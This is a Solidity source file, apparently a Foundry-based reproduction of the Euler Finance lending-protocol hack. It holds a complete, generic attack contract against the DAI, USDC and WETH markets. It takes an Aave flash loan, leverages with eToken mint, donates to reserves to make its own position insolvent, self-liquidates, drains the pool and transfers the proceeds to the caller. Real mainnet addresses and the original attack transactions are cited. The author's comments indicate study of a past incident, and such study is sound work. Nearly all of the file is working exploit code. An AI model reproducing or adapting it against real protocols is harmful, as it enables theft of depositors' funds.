// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import "forge-std/interfaces/IERC20.sol";
// import "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
// import "@uniswap-v2-core/contracts/interfaces/IUniswapV2Pair.sol";
// import "@uniswap-v3-periphery/contracts/interfaces/ISwapRouter.sol";
import { Test, console } from "forge-std/Test.sol";


interface ILendingPool {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata modes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

interface IeToken is IERC20{
    function deposit(uint256 subAccountId, uint256 amount) external; // selector 0x6e553f65
    function withdraw(uint256 subAccountId, uint256 amount) external;
    function borrow(uint256 subAccountId, uint256 amount) external;
    function mint(uint256 subAccountId, uint256 amount) external;
    function donateToReserves(uint256 subAccountId, uint256 amount) external;
    function convertBalanceToUnderlying(uint256 shares) external view returns (uint256);
    // function decimals() external returns (uint256);
}
interface IdToken is IERC20{
    function borrow(uint256 subAccountId, uint256 amount) external;
    function mint(uint256 subAccountId, uint256 amount) external;
    function balanceOfUnderlying(address account) external view returns (uint256);
    function repay(uint256 subAccountId, uint256 amount) external;
    // function decimals() external returns (uint256);
}

interface IWETH is IERC20 {
    function deposit(uint256 amount) external payable;
    function withdraw(uint256 amount) external;
}

interface IEulerMarkets {
    function enterMarket(uint subAccountId, address newMarket) external;
    function getEnteredMarkets(address account) external view returns (address[] memory);
    function interestAccumulator(address underlying) external view returns (uint256);
}

interface IEulerPool {
    function getAccountStatus(address account) external view returns (uint256 status);
}

enum Target {
    DAI,
    USDC,
    WETH
}

/** @dev
* This/these contracts are the complete attack with the generic logic for all the Euluer exploit attacks (DAI, USDC, WETH)
* Refer to "EulerAttack.sol" for my initial run through of the logic for just the DAI attack
* DAI Tx hash: https://etherscan.io/tx/0xc310a0affe2169d1f6feec1c63dbc7f7c62a887fa48795d327d4d2da2d6b111d
* USDC tx hash: https://etherscan.io/tx/0x465a6780145f1efe3ab52f94c006065575712d2003d83d85481f3d110ed131d9
* WETH tx hash: https://etherscan.io/tx/0x47ac3527d02e6b9631c77fad1cdee7bfa77a8a7bfd4880dccbda5146ace4088f
*/

contract EulerExploitDeployer {
    constructor(Target _target) {
        // Deploy the EulerExploiterComplete contract with the target address
        EulerExploiterComplete mainExploiter = new EulerExploiterComplete();
        mainExploiter.attack(_target, msg.sender);
    }
}


contract EulerExploiterComplete {

    // using SafeERC20 for IERC20;

    address EULER_POOL = 0x27182842E098f60e3D576794A5bFFb0777E025d3; //I thnk pool is the best name??? I don't think we interact with it directly but need to approve it for deposits
    // IEulerMarkets public constant EULER_MARKETS = IEulerMarkets(0x3520d5A913427E6f0D6A83e07CcB7c3415A9Ed5e);

    ILendingPool public constant AAVE_LENDING_POOL = ILendingPool(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);

    // Token addresses
    address constant DAI_ADDR = 0x6B175474E89094C44Da98b954EedeAC495271d0F;
    address constant eDAI_ADDR = 0xe025E3ca2bE02316033184551D4d3Aa22024D9DC;
    address constant dDAI_ADDR = 0x6085Bc95F506c326DCBCD7A6dd6c79FBc18d4686;

    address constant USDC_ADDR = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant eUSDC_ADDR = 0xEb91861f8A4e1C12333F42DCE8fB0Ecdc28dA716;
    address constant dUSDC_ADDR = 0x84721A3dB22EB852233AEAE74f9bC8477F8bcc42;

    address constant WETH_ADDR = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant eWETH_ADDR = 0x1b808F49ADD4b8C6b5117d9681cF7312Fcf0dC1D;
    address constant dWETH_ADDR = 0x62e28f054efc24b26A794F5C1249B6349454352C;

    constructor() {}

    function attack(Target _target, address _proposer) external {
        // console.log("INSIDE ATTACK FUNCTION");
        // console.log("msg sender: ", msg.sender);
        // console.log("this address", address(this));

        address[] memory assets = new address[](1);
        // assets[0] = address(DAI);

        uint256[] memory amounts = new uint256[](1);
        // amounts[0] = 30_000_000e18; // 20,000,000 DAI (18 decimals)
        
        uint256[] memory modes = new uint256[](1);
        modes[0] = 0; // 0 for no debt

        bytes memory params;

        if (_target == Target.DAI) {
            assets[0] = address(DAI_ADDR);
            amounts[0] = 30_000_000e18; // 30 million DAI
            params = abi.encode(
                DAI_ADDR,
                eDAI_ADDR,
                dDAI_ADDR
            );
        } else if (_target == Target.USDC) {
            assets[0] = address(USDC_ADDR);
            amounts[0] = 210_000_000e6; // 30 million USDC (6 decimals)
            params = abi.encode(
                USDC_ADDR,
                eUSDC_ADDR,
                dUSDC_ADDR
            );
        } else if (_target == Target.WETH) {
            assets[0] = address(WETH_ADDR);
            amounts[0] = 20_895e18; // 30,000 WETH (18 decimals)
            params = abi.encode(
                WETH_ADDR,
                eWETH_ADDR,
                dWETH_ADDR
            );
        } else {
            revert("Invalid target");
        }


        AAVE_LENDING_POOL.flashLoan(
            address(this), // receiver
            assets, // assets
            amounts, // amounts
            modes, // modes (0 = no debt)
            address(this), // onBehalfOf
            params, // params
            0 // referralCode
        );

        string[3] memory tokenNames = ["DAI", "USDC", "WETH"];
        // console.log("Target: ", tokenNames[uint256(_target)]);
        console.log("Flashloan completed for asset: ", tokenNames[uint256(_target)]);
        console.log("Final Balance: ", IERC20(assets[0]).balanceOf(address(this)));
        bool success = IERC20(assets[0]).transfer(_proposer, IERC20(assets[0]).balanceOf(address(this)));
        require(success, "Transfer to msg.sender failed");
    }

    function executeOperation(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address initiator,
        bytes calldata params
  ) external returns (bool) {
        // console.log("INSIDE EXECUTE OPERATION");
        // console.log("address(this): ", address(this));
        // console.log("DAI BALANCE: ", DAI.balanceOf(address(this)));

        (address tokenAddr, address eTokenAddr, address dTokenAddr) = abi.decode(params, (address, address, address));

        EulerAttacker secondContract = new EulerAttacker();
        // console.log("Second contract address: ", address(secondContract));

        
        (bool success, ) = address(secondContract).delegatecall(
            abi.encodeWithSignature(
                "enterMarket(address,address,address)",
                tokenAddr,
                eTokenAddr,
                dTokenAddr
            )
        );   

        require(success, "Delegatecall to second contract failed");

        for (uint256 i = 0; i < assets.length; i++) {
            uint256 amountOwed = amounts[i] + premiums[i];
            // console.log("Amount owed for asset %s: %s", assets[i], amountOwed);
            // console.log("Balance before repayment: %s", IERC20(assets[i]).balanceOf(address(this)));
            // console.log(amountOwed <= IERC20(assets[i]).balanceOf(address(this)));
            IERC20(assets[i]).approve(address(AAVE_LENDING_POOL), amountOwed);
        }
        initiator;params;
        return true;
    }
}

contract EulerAttacker {

    // using SafeERC20 for IERC20;

    address EULER_POOL = 0x27182842E098f60e3D576794A5bFFb0777E025d3; //I thnk pool is the best name??? I don't think we interact with it directly but need to approve it for deposits
    // IEulerMarkets public constant EULER_MARKETS = IEulerMarkets(0x3520d5A913427E6f0D6A83e07CcB7c3415A9Ed5e);

    ILendingPool public constant AAVE_LENDING_POOL = ILendingPool(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);

    // Generic interfaces
    IERC20 public Token;
    IeToken public eToken;
    IdToken public dToken;

    constructor() {        
    }

    // function exec() external {
    //     console.log("INSIDE SECOND CONTRACT");
    //     console.log(msg.sender);
    //     enterMarket();
    // }

    function enterMarket(address _token, address _eToken, address _dToken) public {
        // console.log("INSIDE SECOND CONTRACT ENTER MARKET");
        Token = IERC20(_token);
        eToken = IeToken(_eToken);
        dToken = IdToken(_dToken);

        uint256 depositAmount = Token.balanceOf(address(this)) * 2 / 3; 

        Token.approve(address(EULER_POOL), depositAmount);
        eToken.deposit(0, depositAmount);
        // console.log("Firsat deposit: ", depositAmount);
        // console.log("etoken Balance after deposit: ", eToken.balanceOf(address(this)));
        // console.log("dtoken Balance after deposit: ", dToken.balanceOf(address(this)));
        

        uint256 mintAmount = 10* (eToken.balanceOf(address(this))/(10**eToken.decimals())) * (10**Token.decimals());
        // console.log("mintAmount: ", mintAmount);
        IEulerMarkets(0x3520d5a913427E6F0D6A83E07ccD4A4da316e4d3).enterMarket(0, _token);
        // console.log("Entered market for: ", _token);
        // address[] memory test = IEulerMarkets(0x3520d5a913427E6F0D6A83E07ccD4A4da316e4d3).getEnteredMarkets(address(this)); // Enter the market for DAI - nvm this was not needed
        // console.log("Entered Markets: ", test.length);
        // console.log("e decimals:", eToken.decimals());
        // console.log("std decimals:" , Token.decimals()); //of course.. I see why DAI was working but USDC wasn't 1e6 != 1e18 who knew
        eToken.mint(0, mintAmount);
        // eToken.borrow(0, mintAmount);
        // console.log('Token Balance after first mint: ', Token.balanceOf(address(this)));
        // console.log("eToken Balance after first mint: ", eToken.balanceOf(address(this)));
        // console.log("dToken Balance After First mint: ", dToken.balanceOf(address(this)));

        // console.log("mintAmount in underlying: ", (mintAmount * eToken.convertBalanceToUnderlying(1e18)) / 1e18); // Ok I actually had this wrong in the first contract - I guess it still worked for the DAI quantities

        depositAmount = Token.balanceOf(address(this));

        Token.approve(address(EULER_POOL), depositAmount);
        // console.log("second deposit amount: ", depositAmount);
        eToken.deposit(0, depositAmount); // Deposit the rest of the borrowed DAI to make position healthier
        // console.log("deposited rest of borrowed Token to make position healthier");

        eToken.mint(0, mintAmount); // Mint more eDAI to increase the position health

        // console.log("Token BALANCE AFTER SECOND MINT: ", Token.balanceOf(address(this)));
        // console.log("eToken BALANCE AFTER SECOND MINT: ", eToken.balanceOf(address(this)));
        // console.log("dToken BALANCE AFTER SECOND MINT: ", dToken.balanceOf(address(this)));

        // uint256 status = IEulerPool(EULER_POOL).getAccountStatus(address(this));
        // console.log("Euler Account Status: ", status);

        uint256 donateAmount = 10 * depositAmount * (10**eToken.decimals()) / (10**Token.decimals());

        eToken.donateToReserves(0, donateAmount); // Donate 100,000,000 eToken to reserves to make position healthy

        // console.log("Token BALANCE AFTER DONATE TO RESERVES: ", Token.balanceOf(address(this)));
        // console.log("eToken BALANCE AFTER DONATE TO RESERVES: ", eToken.balanceOf(address(this)));
        // console.log("dToken BALANCE AFTER DONATE TO RESERVES: ", dToken.balanceOf(address(this)));

        // address[] memory test = IEulerMarkets(0x3520d5a913427E6F0D6A83E07ccD4A4da316e4d3).getEnteredMarkets(address(this)); // Enter the market for DAI - nvm this was not needed
        // console.log("Entered Markets: ", test.length);

        // console.log("Exploit msg.sender: ", msg.sender);
        // console.log("Exploit address: ", address(this));

        new EulerExploitLiquidator(address(this), address(Token), address(eToken), address(dToken));

    }
}

interface IEulerLiquidation {
    function liquidate(
        address violator,
        address underlying, // the debt asset (DAI)
        address collateral, // the collateral asset (also DAI in this leg)
        uint repay,         // how much of violator's DAI debt you'll repay (in underlying units)
        uint minYield       // min eToken "yield" you expect (slippage guard)
    ) external;
    struct LiquidationOpportunity {
        uint repay;
        uint yield;
        uint healthScore;
        uint baseDiscount;
        uint discount;
        uint conversionRate;
    }
    function checkLiquidation(
        address liquidator,
        address violator,
        address underlying, // debt asset (DAI)
        address collateral  // collateral asset (DAI for the DAI leg)
    ) external returns (LiquidationOpportunity memory);
}

contract EulerExploitLiquidator {

    address EULER_POOL = 0x27182842E098f60e3D576794A5bFFb0777E025d3;

    // IERC20 DAI = IERC20(0x6B175474E89094C44Da98b954EedeAC495271d0F); 

    // IeToken eDAI = IeToken(0xe025E3ca2bE02316033184551D4d3Aa22024D9DC); // Euler Equity DAI
    // IdToken dDAI = IdToken(0x6085Bc95F506c326DCBCD7A6dd6c79FBc18d4686); // Euler Debt DAI

    IEulerLiquidation public constant EulerLiquidation = IEulerLiquidation(0xf43ce1d09050BAfd6980dD43Cde2aB9F18C85b34); // Liquidation proxy
    IEulerMarkets public constant EulerMarkets = IEulerMarkets(0x3520d5a913427E6F0D6A83E07ccD4A4da316e4d3); // Euler Markets

     // Generic interfaces
    IERC20 public Token;
    IeToken public eToken;
    IdToken public dToken;

    constructor(address _proposer, address _token, address _eToken, address _dToken) {
        // console.log("INSIDE LIQUIDATOR CONTRACT");
        Token = IERC20(_token);
        eToken = IeToken(_eToken);
        dToken = IdToken(_dToken);
        
        // console.log(dDAI.balanceOfUnderlying(msg.sender));
        // uint256 shares = dToken.balanceOf(msg.sender);
        // console.log(shares);
        // uint256 acc = IEulerMarkets(0x3520d5a913427E6F0D6A83E07ccD4A4da316e4d3).interestAccumulator(address(DAI));
        // uint256 debt = (shares * acc) / 1e27;
        // console.log("Debt: ", debt);

        IEulerLiquidation.LiquidationOpportunity memory liq = EulerLiquidation.checkLiquidation(address(this), msg.sender, _token, _token);
        // console.log("Liquidation Opportunity - repay: ", liq.repay);
        // console.log("Liquidation Opportunity - yield: ", liq.yield);
        // console.log("Liquidation Opportunity - healthScore: ", liq.healthScore);
        // console.log("Liquidation Opportunity - baseDiscount: ", liq.baseDiscount);
        // console.log("Liquidation Opportunity - discount: ", liq.discount);
        // console.log("Liquidation Opportunity - conversionRate: ", liq.conversionRate);

        EulerLiquidation.liquidate(
            msg.sender, _token, _token, liq.repay, liq.yield-1 // That -1 fixed ALL my problems
        );
        // console.log("Liquidation complete");
        // console.log("Token BALANCE: ", Token.balanceOf(address(this)));
        // console.log("eToken BALANCE: ", eToken.balanceOf(address(this)));
        // console.log("dToken BALANCE: ", dToken.balanceOf(address(this)));
        // console.log("Token BALANCE OF exploiter: ", Token.balanceOf(msg.sender));
        // console.log("eToken BALANCE OF exploiter: ", eToken.balanceOf(msg.sender));
        // console.log("dToken BALANCE OF exploiter: ", dToken.balanceOf(msg.sender));
        
        
        //collateral in underlying
        uint256 eShares = eToken.balanceOf(address(this));
        uint256 C = eToken.convertBalanceToUnderlying(eShares);
        // console.log("Collateral in underlying: ", C);

        // debt in underlying
        uint256 dShares = dToken.balanceOf(address(this));
        uint256 acc = EulerMarkets.interestAccumulator(address(Token));
        uint256 D = (dShares * acc) / 1e27; // Convert to human-readable format
        // console.log("Debt in underlying: ", D); 

        uint256 amounttoWithdraw = C - D; // Amount to withdraw in underlying units
        // console.log("Amount to withdraw in underlying units: ", amounttoWithdraw);
        // console.log("Token balance of Pool:", Token.balanceOf(EULER_POOL)); //oh hahaha I was wondering why the HELL my amount to withdraw was reverting... THE POOL DOESN'T HAVE ENOUGH Token
        if (amounttoWithdraw > Token.balanceOf(EULER_POOL)) {
            amounttoWithdraw = Token.balanceOf(EULER_POOL);
        }
        eToken.withdraw(0, amounttoWithdraw); // Withdraw all eToken to Token
        // console.log("Withdrew all eToken to Token");
        // console.log("Token BALANCE AFTER WITHDRAW: ", Token.balanceOf(address(this)));
        // console.log("eToken BALANCE AFTER WITHDRAW: ", eToken.balanceOf(address(this)));
        // console.log("dToken BALANCE AFTER WITHDRAW: ", dToken.balanceOf(address(this)));

        // console.log("Liquidator msg.sender: ", msg.sender);

        Token.transfer(_proposer, Token.balanceOf(address(this))); // Transfer all Token to the exploiter
        // console.log("Proposer:" , _proposer);
    }

    
    
}